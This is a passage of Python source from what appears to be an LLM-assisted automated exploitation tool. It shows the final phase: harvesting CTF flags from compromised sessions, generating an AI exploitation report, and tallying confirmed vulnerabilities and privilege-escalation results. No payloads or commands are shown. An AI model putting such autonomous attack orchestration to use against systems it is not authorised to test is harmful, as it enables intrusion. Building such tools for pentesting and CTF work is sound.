                progress_callback(
                    f"FLAG HUNT: searching {len(all_sessions)} session(s) for captured flags..."
                )
            seen_flag_paths = set()
            for session in all_sessions:
                session_flags = self.capture_flags(
                    session.get("session_id"), host=session.get("host", target_ip)
                )
                for flag in session_flags:
                    key = (flag.get("host", ""), flag.get("path", ""))
                    if key not in seen_flag_paths:
                        seen_flag_paths.add(key)
                        ctf_flags.append(flag)
            if progress_callback:
                progress_callback(f"Flag hunt complete: {len(ctf_flags)} flag(s) secured.")

        # Phase 4: Final LLM analysis
        if progress_callback:
            progress_callback("LLM generating final exploitation report...")

        final_analysis = ai_analyzer.analyze_exploitation(
            findings, all_results, all_sessions, target_ip
        )

        # Enforce accuracy: nothing is compromised without an active session
        if not all_sessions:
            final_analysis["compromised"] = []

        confirmed_vulnerabilities = [
            {
                "host": target_ip,
                "port": result.get("port"),
                "module": result.get("module"),
                "cve_ids": result.get("cve_ids", []),
                "proof_type": (
                    "local_privilege_escalation_session"
                    if result.get("phase") in ("nuclear_local_privilege_escalation", "ctf_local_privilege_escalation")
                    else "session" if result.get("status") == "success"
                    else "read_only_native_proof"
                ),
                "evidence": result.get("output", ""),
            }
            for result in all_results
            if result.get("status") in ("success", "proof_obtained")
        ]
        final_analysis["confirmed_vulnerabilities"] = confirmed_vulnerabilities
        final_analysis["local_escalation_candidates"] = local_escalation_candidates

        return {
            "results": all_results,
            "sessions": all_sessions,
            "plan": plan,
            "final_analysis": final_analysis,
            "cve_module_matches": cve_module_matches,
            "exploit_chain": exploit_chain,
            "confirmed_vulnerabilities": confirmed_vulnerabilities,
            "local_escalation_candidates": local_escalation_candidates,
            "post_exploit_assessment": post_exploit_assessment,
            "ctf_flags": ctf_flags,
            "total_exploits_tried": len(all_results),
            "successful_exploits": sum(
                1 for result in all_results
                if result.get("status") in ("success", "proof_obtained")
            ),
        }
